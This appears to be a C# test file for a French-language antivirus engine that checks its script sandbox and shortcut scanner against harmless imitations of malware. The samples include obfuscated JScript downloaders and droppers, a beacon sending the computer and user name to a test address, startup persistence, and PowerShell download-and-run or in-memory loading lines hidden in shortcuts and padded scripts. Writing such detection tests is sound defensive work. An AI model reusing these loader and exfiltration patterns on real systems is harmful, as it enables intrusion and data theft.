using System.Diagnostics;
using System.Text;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Scripts;
using Rempart.Core.Models;

namespace Rempart.Service.Cli;

/// <summary>
/// Bac à sable des scripts : imitations INOFFENSIVES (adresses réservées aux tests 192.0.2.x, faux programme de 512 octets
/// qui ne fait rien) exécutées sur le faux Windows du bac à sable, scripts sains, et limites (boucle sans fin, récursion,
/// mémoire). Les mots sensibles sont découpés (S) pour que ce programme ne contienne aucun motif d'attaque complet.
/// </summary>
internal static class ScriptEmulatorTests
{
    private static string S(params string[] parts) => string.Concat(parts);

    public static void Run(ScanEngine engine, ScanOptions options, Action<string, bool, string> truth)
    {
        string url = "http://192.0.2.10/";
        string shell = S("WScr", "ipt.Sh", "ell"), fso = S("Scripting.FileSys", "temObject"), http = S("MSXML2.XML", "HTTP");
        string stream = S("ADODB", ".Stream"), activeX = S("Active", "XObject"), dom = S("Microsoft.XML", "DOM");
        string run = S("R", "un"), save = S("SaveTo", "File"), startup = S("Start", "up");

        static byte[] Shortcut(string target, string arguments, string icon)
        {
            // En-tête MS-SHLLINK (76 octets), chemin relatif + arguments + icône en Unicode.
            using var ms = new MemoryStream();
            var w = new BinaryWriter(ms, Encoding.Unicode);
            w.Write(0x4C);
            w.Write(new Guid("00021401-0000-0000-C000-000000000046").ToByteArray());
            w.Write(0x8u | 0x20u | 0x40u | 0x80u);
            w.Write(new byte[0x4C - 0x18]);
            foreach (string part in new[] { target, arguments, icon })
            {
                w.Write((ushort)part.Length);
                w.Write(Encoding.Unicode.GetBytes(part));
            }

            w.Write(0);
            return ms.ToArray();
        }

        EmulationEvidence Ev(string js, string name = "facture.js", TimeSpan? budget = null) =>
            ScriptEmulator.Evidence(ScriptEmulator.Emulate(js, ".js", name, budget));

        ScriptOpinion Opinion(string js, EmulationEvidence ev) => ScriptBrain.Examine(js, ".js", ev);

        // 1. Tableau de chaînes mélangé + fonction de lecture (camouflage des bibliothèques d'obscurcissement).
        string words = string.Join(",", new[] { shell, run, "cmd /c echo rempart-test > %TEMP%\\t.txt", activeX }
            .Select(w => "'" + Convert.ToBase64String(Encoding.UTF8.GetBytes(w)) + "'"));
        string packed = "var _0x1=[" + words + "];function _0x2(i){return decodeURIComponent(escape(atob(_0x1[i])));}\n" +
                        "function atob(s){var c='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/',o='',b=0,n=0;" +
                        "for(var i=0;i<s.length;i++){var v=c.indexOf(s.charAt(i));if(v<0)continue;b=(b<<6)|v;n+=6;if(n>=8){n-=8;o+=String.fromCharCode((b>>n)&255);}}return o;}\n" +
                        "var _0x3=new this[_0x2(3)](_0x2(0));_0x3[_0x2(1)](_0x2(2),0,false);";
        var ev1 = Ev(packed);
        truth("Bac à sable : commande cachée dans un tableau de chaînes", ev1.Commands.Any(c => c.Contains("rempart-test", StringComparison.Ordinal)) &&
              ev1.Report.Completed, "la commande est vue en clair, exécutée nulle part");
        var op1 = Opinion(packed, ev1);
        truth($"Bac à sable : avis sur le tableau de chaînes ({op1.Finding?.Score})", op1.Finding is { Score: >= 80 } &&
              op1.Hidden.HasFlag(ScriptCapability.Launch), "lancement caché → chargeur caché");

        // 2. Télécharge, enregistre avec un flux binaire, puis lance le fichier enregistré.
        string loader = $"var x=new {activeX}('{http}');x.open('GET','{url}p.bin',false);x.send();\n" +
                        $"var s=new {activeX}('{stream}');s.Type=1;s.Open();s.Write(x.{S("response", "Body")});\n" +
                        $"var p=new {activeX}('{shell}').ExpandEnvironmentStrings('%TEMP%')+'\\\\p.exe';s.{save}(p,2);s.Close();\n" +
                        $"new {activeX}('{shell}').{run}(p,0);";
        var ev2 = Ev(loader);
        truth("Bac à sable : télécharge, enregistre, lance", ev2.Urls.Contains(url + "p.bin") &&
              ev2.Files.Any(f => f.Path.EndsWith(@"\AppData\Local\Temp\p.exe", StringComparison.OrdinalIgnoreCase)) &&
              ev2.Commands.Any(c => c.EndsWith(@"\p.exe", StringComparison.OrdinalIgnoreCase)), "adresse, fichier et commande notés");
        var op2 = Opinion(loader, ev2);
        truth($"Bac à sable : avis sur le téléchargeur ({op2.Finding?.Score})", op2.Finding is { Score: >= 70, Name: "Rempart:Script/Downloader" } &&
              op2.Finding.Description.Contains("bac à sable", StringComparison.Ordinal), "chaîne complète vue, expliquée");

        // 3. Compilation conditionnelle de JScript (code caché dans un commentaire que seul Windows exécute).
        string cc = $"/*@cc_on\n@if (@_jscript_version >= 5)\nvar w = new {activeX}('{shell}'); w.{run}('notepad.exe');\n@end\n@*/";
        var ev3 = Ev(cc);
        truth("Bac à sable : code caché en compilation conditionnelle", ev3.Commands.Contains("notepad.exe"), "@cc_on et @if lus comme Windows");
        truth("Bac à sable : annotations web laissées en commentaire", ScriptEmulator.Prepare("var a = /*@__PURE__*/ f();") == "var a = /*@__PURE__*/ f();",
              "sans @cc_on, rien ne change");

        // 4. Programme Windows décodé (Base64 via XMLDOM) puis déposé sur le disque.
        byte[] pe = new byte[512];
        pe[0] = (byte)'M';
        pe[1] = (byte)'Z';
        pe[0x3C] = 0x80;
        pe[0x80] = (byte)'P';
        pe[0x81] = (byte)'E';
        string dropper = $"var d=new {activeX}('{dom}').createElement('b');d.dataType='bin.base64';d.text='{Convert.ToBase64String(pe)}';\n" +
                         $"var s=new {activeX}('{stream}');s.Type=1;s.Open();s.Write(d.nodeTypedValue);s.{save}('C:\\\\Users\\\\Public\\\\m.exe',2);";
        var ev4 = Ev(dropper);
        truth("Bac à sable : programme décodé puis déposé", ev4.Programs.Count() == 1 && ev4.Programs.First().AsSpan().SequenceEqual(pe),
              "les octets exacts sont récupérés pour analyse");
        var op4 = Opinion(dropper, ev4);
        truth($"Bac à sable : avis sur le dépôt de programme ({op4.Finding?.Score})", op4.Finding is { Score: >= 85 }, "programme déposé → 85");

        // 5. Se recopie dans le dossier de démarrage.
        string install = $"var f=new {activeX}('{fso}');var sh=new {activeX}('{shell}');\n" +
                         $"f.CopyFile(WScript.{S("ScriptFull", "Name")}, sh.SpecialFolders('{startup}') + '\\\\upd.js', true);";
        var ev5 = Ev(install);
        truth("Bac à sable : se recopie au démarrage", ev5.CopiesSelf && ev5.Persistence.Count == 1, "copie de lui-même vers le démarrage");
        truth($"Bac à sable : avis sur l'auto-installation ({Opinion(install, ev5).Finding?.Score})",
              Opinion(install, ev5).Finding is { Score: >= 80 }, "recopie + démarrage → 80");

        // 6. Envoie le nom du PC à une adresse Internet, en boucle (porte dérobée qui attend ses ordres).
        string beacon = $"var n=new {activeX}('WScript.Network');while(true){{var x=new {activeX}('{http}');" +
                        $"x.open('POST','{url}is-ready',false);x.send(n.ComputerName+'|'+n.UserName);var r=x.responseText;" +
                        "if(r.length>0){eval(r);}WScript.Sleep(5000);}";
        var sw = Stopwatch.StartNew();
        var ev6 = Ev(beacon, budget: TimeSpan.FromSeconds(1));
        truth($"Bac à sable : boucle d'attente arrêtée ({sw.ElapsedMilliseconds} ms)", ev6.Report.TimedOut && sw.ElapsedMilliseconds < 5_000,
              "temps compté, aucune vraie attente");
        var op6 = Opinion(beacon, ev6);
        truth($"Bac à sable : avis sur la description du PC envoyée ({op6.Finding?.Score})", op6.Finding is { Name: "Rempart:Script/Backdoor", Score: >= 70 },
              "nom du faux PC retrouvé dans l'envoi");

        // 7. Ressemble à une bibliothèque web, mais se sert de Windows une fois exécuté.
        string disguised = "(function(window){'use strict';var document={};window.app={};var k=['Acti'+'veX'+'Object','WScr'+'ipt.Sh'+'ell'];" +
                           "var o=new window[k[0]](k[1]);o['R'+'un'](String.fromCharCode(99,109,100,32,47,99,32,101,99,104,111,32,114,101,109,112,97,114,116,45,116,101,115,116),0);})(this);";
        bool web = ScriptUnfolder.LooksLikeWebScript(disguised);
        var ev7 = Ev(disguised);
        var op7 = Opinion(disguised, ev7);
        truth($"Bac à sable : faux script web démasqué ({op7.Finding?.Score})", web && ev7.UsedWindows && op7.Finding is { Score: >= 70 },
              "classé web au premier regard, script Windows à l'exécution");

        // 8. Scripts sains.
        string admin = $"var sh=new {activeX}('{shell}');var t=sh.ExpandEnvironmentStrings('%TEMP%');WScript.Echo('Dossier temporaire : '+t);\n" +
                       "var d=new Date();WScript.Echo(d.getFullYear());";
        var ev8 = Ev(admin);
        truth("Bac à sable : petit script d'administration", ev8.Report.Completed && Opinion(admin, ev8).Finding is null, "aucun avis");
        string library = "(function(g){'use strict';function add(a,b){return a+b;}g.util={add:add,list:[1,2,3].map(function(x){return x*2;})};" +
                         "if(typeof document!=='undefined'){document.title='x';}})(this);";
        var ev9 = Ev(library);
        truth("Bac à sable : bibliothèque web", !ev9.UsedWindows && Opinion(library, ev9).Finding is null, "aucun objet de Windows, aucun avis");
        string quits = $"WScript.Quit(0);new {activeX}('{shell}').{run}('calc.exe');";
        var ev10 = Ev(quits);
        truth("Bac à sable : WScript.Quit arrête le script", ev10.Report.Completed && ev10.Commands.Count == 0, "rien après la sortie");

        // Code fabriqué par le constructeur des fonctions (ruse des obscurcisseurs), arguments de WScript vides.
        string ctor = $"if(WScript.Arguments.length!==0||WScript.Arguments.Count()!==0){{throw 1;}}" +
                      $"var f=(function(){{}}).constructor;f(\"var w=new {activeX}('{shell}');w.{run}('calc.exe');\")();";
        var ev11 = Ev(ctor);
        truth("Bac à sable : code fabriqué par le constructeur des fonctions", ev11.Commands.Contains("calc.exe") && ev11.Code.Count == 1,
              "code noté puis exécuté sur le faux Windows");

        // 9. Limites : récursion sans fin, imbrication extrême, mémoire.
        sw.Restart();
        var deep = ScriptEmulator.Emulate("function f(n){return f(n+1)+1;} f(0);", ".js", "r.js", TimeSpan.FromSeconds(1));
        var nested = ScriptEmulator.Emulate(new string('(', 5_000) + "1" + new string(')', 5_000) + ";", ".js", "n.js", TimeSpan.FromSeconds(1));
        var hog = ScriptEmulator.Emulate("var a=[];while(true){a.push(new Array(100000).join('x'));}", ".js", "m.js", TimeSpan.FromSeconds(2));
        truth($"Bac à sable : limites tenues ({sw.ElapsedMilliseconds} ms)", !deep.Completed && !hog.Completed && !nested.Crashed && !deep.Crashed &&
              sw.ElapsedMilliseconds < 15_000, "récursion, imbrication et mémoire arrêtées proprement");

        // 10. Raccourcis lus comme Windows : cible, arguments repoussés derrière des espaces, icône de document.
        var lo = new ScanOptions { MaliciousThreshold = options.MaliciousThreshold, SuspiciousThreshold = options.SuspiciousThreshold, UseCache = false };
        string ps = S(@"..\..\..\Windows\System32\WindowsPower", @"Shell\v1.0\power", "shell.exe");
        string lnkArgs = new string(' ', 280) + S("-w hid", "den -c \"iwr ", url, "a.exe -Out", "File $env:TEMP\\a.exe; st", "art $env:TEMP\\a.exe\"");
        byte[] trapped = Shortcut(ps, lnkArgs, @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe,11");
        var link = ShortcutReader.Read(trapped);
        truth("Raccourcis : cible et arguments lus", link is { } l && l.Target!.EndsWith(S("power", "shell.exe"), StringComparison.OrdinalIgnoreCase) &&
              l.Arguments.TrimStart().StartsWith("-w", StringComparison.Ordinal), "comme Windows au double-clic");
        var lr = engine.ScanBuffer(trapped, "facture.pdf.lnk", lo);
        truth($"Raccourcis : raccourci piégé ({lr.Score})", lr.Verdict == Verdict.Malicious &&
              lr.Findings.Any(f => f.RuleId == "LNK.PADDING") && lr.Findings.Any(f => f.Description.StartsWith("Raccourci : ", StringComparison.Ordinal)),
              "commande cachée derrière des espaces, jugée comme au lancement");
        var calm = engine.ScanBuffer(Shortcut(@"C:\Program Files\Atelier\atelier.exe", "--profil travail", @"C:\Program Files\Atelier\atelier.exe,0"),
            "Atelier.lnk", lo);
        truth($"Raccourcis : raccourci ordinaire ({calm.Score})", calm.Verdict == Verdict.Clean, "aucun avis");

        // Fin du raccourci coupée ou abîmée : ce qui a été lu (cible, arguments) suffit toujours à le juger.
        var cut = engine.ScanBuffer(trapped[..^40], "facture.pdf.lnk", lo);
        truth($"Raccourcis : raccourci piégé dont la fin manque ({cut.Score})", cut.Verdict == Verdict.Malicious, "jugé sur ce qui reste");

        // Deux programmes dans le même raccourci : celui qui s'affiche et celui qui part.
        static byte[] TwoTargets(byte[] link, string environment)
        {
            byte[] block = new byte[0x314];
            BitConverter.GetBytes(0x314).CopyTo(block, 0);
            BitConverter.GetBytes(0xA0000001).CopyTo(block, 4);
            Encoding.Latin1.GetBytes(environment).CopyTo(block, 8);
            Encoding.Unicode.GetBytes(environment).CopyTo(block, 8 + 260);
            return [.. link[..^4], .. block, 0, 0, 0, 0];
        }

        const string Workshop = @"..\Atelier\atelier.exe", WorkshopPath = @"%ProgramFiles%\Atelier\atelier.exe";
        var two = engine.ScanBuffer(TwoTargets(Shortcut(ps, lnkArgs.Trim(), WorkshopPath), WorkshopPath), "Atelier.lnk", lo);
        var same = engine.ScanBuffer(TwoTargets(Shortcut(Workshop, "--profil travail", WorkshopPath), WorkshopPath), "Atelier.lnk", lo);
        truth($"Raccourcis : un programme affiché, un autre lancé ({two.Score}, ordinaire {same.Score})", two.Verdict == Verdict.Malicious && same.Verdict == Verdict.Clean,
            "chaque programme désigné est jugé");

        // Raccourcis livrés avec Windows et Visual Studio : le même programme y est écrit deux fois, autrement.
        static byte[] WithItems(byte[] link, string name)
        {
            static byte[] Item(byte[] body) => [(byte)(body.Length + 2), 0, .. body];
            byte[] date = [0xA7, 0x5C, 0x54, 0x25]; // lue comme du texte, une date donne des lettres chinoises
            byte[] shortName = Encoding.Latin1.GetBytes(name + (name.Length % 2 == 0 ? "\0\0" : "\0")), wide = Encoding.Unicode.GetBytes(name + "\0");
            byte[] more = [(byte)(48 + wide.Length), 0, 9, 0, 4, 0, 0xEF, 0xBE, .. date, .. date, 0x2E, 0, .. new byte[28], .. wide, 0x1E, 0];
            byte[] drive = Item([0x2F, .. "C:\\"u8, .. new byte[19]]), file = Item([0x32, 0, 0, 0xE0, 6, 0, .. date, 0x20, 0, .. shortName, .. more]);
            byte[] copy = [.. link[..0x4C], (byte)(drive.Length + file.Length + 2), 0, .. drive, .. file, 0, 0, .. link[0x4C..]];
            copy[0x14] |= 1;
            return copy;
        }

        string prompt = @"C:\Windows\System32\" + S("cm", "d.exe");
        ScanResult[] shipped =
        [
            engine.ScanBuffer(WithItems(Shortcut(ps, "", ps + ",0"), S("power", "shell.exe")), "Console.lnk", lo),
            engine.ScanBuffer(TwoTargets(Shortcut(prompt, "/k \"C:\\Program Files\\Atelier\\outils.bat\"", prompt + ",0"), "%comspec%"), "Outils.lnk", lo)
        ];
        var behind = ShortcutReader.Read(WithItems(Shortcut(Workshop, lnkArgs.Trim(), WorkshopPath), S("power", "shell.exe")));
        truth($"Raccourcis : ceux de Windows et de Visual Studio ({shipped.Sum(s => s.Findings.Count(f => f.RuleId == "LNK.TWOTARGETS"))})",
            shipped.All(s => s.Findings.All(f => f.RuleId != "LNK.TWOTARGETS")) &&
            behind is { Target: { } main, OtherTargets: [Workshop] } && main.EndsWith(@"\" + S("power", "shell.exe"), StringComparison.Ordinal),
            "un même programme écrit deux fois n'est pas une ruse ; un second, différent, est lu en entier");

        // Textes écrits pour faire tourner l'analyse à vide : elle doit rester courte, et trouver quand même.
        sw.Restart();
        string hostile = string.Concat(Enumerable.Repeat("<script ", 60_000));
        engine.ScanBuffer(Encoding.UTF8.GetBytes(hostile), "page.hta", lo);
        long page = sw.ElapsedMilliseconds;
        sw.Restart();
        string command = S("power", "shell -w hid", "den -c \"i", "wr ", url, "a.exe -Out", "File $env:TEMP\\a.exe; st", "art $env:TEMP\\a.exe\"") + "\r\n";
        string paths = string.Concat(Enumerable.Repeat(@"c:\a ", 60_000)) + "\r\n" + command;
        var found = engine.ScanBuffer(Encoding.UTF8.GetBytes(paths), "outil.bat", lo);
        long trap = sw.ElapsedMilliseconds;
        var alone = engine.ScanBuffer(Encoding.UTF8.GetBytes("echo c:\\a\r\n" + command), "outil.bat", lo);
        truth($"Textes pièges : analyse courte ({page} ms, puis {trap} ms)", page < 12_000 && trap < 20_000 && alone.Score >= 50 && found.Score >= alone.Score,
            $"et la commande cachée après le piège est jugée comme si elle était seule ({found.Score} et {alone.Score})");

        // Scripts gonflés : quelques lignes utiles noyées dans des millions de caractères qui ne servent à rien.
        static string Idle(int length, Func<int, string> line)
        {
            var sb = new StringBuilder(length + 100);
            for (int i = 0; sb.Length < length; i++)
            {
                sb.Append(line(i)).Append("\r\n");
            }

            return sb.ToString();
        }

        sw.Restart();
        string notes = Idle(4_500_000, i => $"rem rivage {i} jardin {i * 7}"), unused = Idle(400_000, i => $"set lampe{i}=nuage{i * 3}");
        int[] padded =
        [
            .. new[] { notes + command + notes, unused + command, command + unused }
                .Select(t => engine.ScanBuffer(Encoding.UTF8.GetBytes("echo c:\\a\r\n" + t), "outil.bat", lo).Score)
        ];
        truth($"Scripts gonflés : jugés comme sans leur remplissage ({string.Join(", ", padded)} pour {alone.Score}, {sw.ElapsedMilliseconds} ms)",
            padded.All(s => s >= alone.Score) && sw.ElapsedMilliseconds < 40_000, "9 millions de caractères de commentaires, ou des variables que rien ne lit");

        string useful = "var jardin = 'rivage';\r\nmontre(jardin);\r\n";
        string core = ScriptCondenser.Condense(Idle(300_000, i => $"var lampe{i} = 'nuage{i}';") + useful, ".js") ?? "";
        string real = Idle(300_000, i => $"montre('lampe {i}', {i * 13}, table[{i}]);");
        truth($"Scripts gonflés : seul le remplissage est retiré ({core.Length} caractères gardés)", core.Contains("jardin = 'rivage'", StringComparison.Ordinal) &&
            core.Contains("montre(jardin)", StringComparison.Ordinal) && core.Length < 200 && ScriptCondenser.Condense(real, ".js") is null,
            "une variable lue plus loin est gardée, un vrai gros script n'est pas touché");

        // L'excuse « installe un outil connu avec le script officiel » ne vaut que pour un texte lu jusqu'au bout.
        string official = S("i", "ex ((New-Object Net.Web", "Client).Download", "String('https://community.chocolatey.org/install.ps1'))") + "\r\n";
        string far = Idle(420_000, i => $"# rivage {i} jardin {i * 7}");
        truth("Installation officielle : excusée seule, jamais devant un long remplissage", ScriptTells.OnlyOfficialInstall(official) && !ScriptTells.OnlyOfficialInstall(official + far),
            "une commande cachée plus loin n'en profite pas");

        // Cible rangée sur un autre ordinateur (bloc réseau du format) : serveur d'Internet ou partage de l'entreprise.
        static byte[] Remote(string share, string rest)
        {
            byte[] s = Encoding.Latin1.GetBytes(share + "\0"), r = Encoding.Latin1.GetBytes(rest + "\0");
            using var ms = new MemoryStream();
            var w = new BinaryWriter(ms);
            w.Write(0x4C);
            w.Write(new Guid("00021401-0000-0000-C000-000000000046").ToByteArray());
            w.Write(2u);
            w.Write(new byte[0x4C - 0x18]);
            foreach (int v in new[] { 0x1C + 0x14 + s.Length + r.Length, 0x1C, 2, 0, 0, 0x1C, 0x1C + 0x14 + s.Length, 0x14 + s.Length, 2, 0x14, 0, 0x20000 })
            {
                w.Write(v);
            }

            w.Write(s);
            w.Write(r);
            w.Write(0);
            return ms.ToArray();
        }

        var webDav = engine.ScanBuffer(Remote(@"\\essai.exemple.invalid@SSL\DavWWWRoot", @"facture\facture.exe"), "facture.lnk", lo);
        var office = engine.ScanBuffer(Remote(@"\\serveur01\commun", @"logiciels\compta.exe"), "Compta.lnk", lo);
        var nas = engine.ScanBuffer(Remote(@"\\nas.exemple.invalid@5006\DavWWWRoot", @"photos\noel.jpg"), "Photos.lnk", lo);
        truth($"Raccourcis : programme rangé sur un serveur d'Internet ({webDav.Score}, entreprise {office.Score})", webDav.Verdict == Verdict.Malicious && office.Verdict == Verdict.Clean && nas.Verdict == Verdict.Clean,
            "bloqué ; le partage d'une entreprise et les photos d'un serveur personnel sont permis");

        // 11. PowerShell en clair qui télécharge un programme .NET et le charge en mémoire, sans fichier.
        string fileless = S("$r = Invoke-Web", "Request ", url, "x.bin -UseBasicParsing\r\n[System.Reflection.Asse", "mbly]::Lo", "ad($r.Content).EntryPoint.Inv", "oke($null, $null)\r\n");
        var fr = engine.ScanBuffer(Encoding.UTF8.GetBytes(fileless), "outil.ps1", lo);
        truth($"Cerveau scripts : chargement en mémoire d'un programme téléchargé ({fr.Score})", fr.Verdict == Verdict.Malicious &&
              fr.Findings.Any(f => f.RuleId == ScriptBrain.RuleId && f.Name == "Rempart:Script/FilelessLoader"), "sans fichier sur le disque, même en clair");

        // 12. Programme isolé (service et outils) : même résultat qu'en mémoire, cache par contenu.
        if (ScriptEmulator.IsolatedRunner is not null)
        {
            string unique = packed + "\n// " + Guid.NewGuid().ToString("N");
            sw.Restart();
            var isolated = ScriptEmulator.TryEmulate(unique, ".js", "facture.js");
            long first = sw.ElapsedMilliseconds;
            sw.Restart();
            var again = ScriptEmulator.TryEmulate(unique, ".js", "facture.js");
            truth($"Bac à sable : programme isolé ({first} ms, puis {sw.ElapsedMilliseconds} ms)",
                  isolated is { } iso && iso.Commands.Any(c => c.Contains("rempart-test", StringComparison.Ordinal)) && ReferenceEquals(isolated, again),
                  "exécuté hors du service, une seule fois par contenu");

            // PC surchargé : un script lu trop vite n'est jamais classé « sain » pour de bon, il est relu quand le PC respire.
            var runner = ScriptEmulator.IsolatedRunner;
            string busy = Path.Combine(Path.GetTempPath(), $"rempart-{Guid.NewGuid():N}.js");
            try
            {
                File.WriteAllText(busy, "var jardin = \"rivage " + Guid.NewGuid().ToString("N") + "\"; WScript.Echo(jardin);");
                ScriptEmulator.IsolatedRunner = (_, _) => new EmulationReport { TimedOut = true, Hurried = true };
                var rushed = engine.ScanFile(busy, new ScanOptions());
                ScriptEmulator.IsolatedRunner = (_, _) => null;
                var absent = engine.ScanFile(busy, new ScanOptions());
                ScriptEmulator.IsolatedRunner = runner;
                var later = engine.ScanFile(busy, new ScanOptions());
                truth("Bac à sable : script relu quand le PC était surchargé", rushed.Incomplete && absent.Incomplete && later is { Incomplete: false, Verdict: Verdict.Clean } &&
                    ReferenceEquals(later, engine.ScanFile(busy, new ScanOptions())), "un résultat incomplet n'est jamais gardé, un résultat complet l'est");
            }
            finally
            {
                ScriptEmulator.IsolatedRunner = runner;
                File.Delete(busy);
            }

            // Chaîne complète : fichier analysé → bac à sable → cerveau → verdict.
            var o = new ScanOptions { MaliciousThreshold = options.MaliciousThreshold, SuspiciousThreshold = options.SuspiciousThreshold, UseCache = false };
            var r = engine.ScanBuffer(Encoding.UTF8.GetBytes(dropper + "\n// " + Guid.NewGuid().ToString("N")), "facture.js", o);
            truth($"Bac à sable : analyse d'un fichier ({r.Score})", r.Verdict == Verdict.Malicious &&
                  r.Findings.Any(f => f.RuleId == ScriptBrain.RuleId && f.Description.Contains("bac à sable", StringComparison.Ordinal)),
                  "verdict expliqué par ce que le script a fait");
        }
    }
}
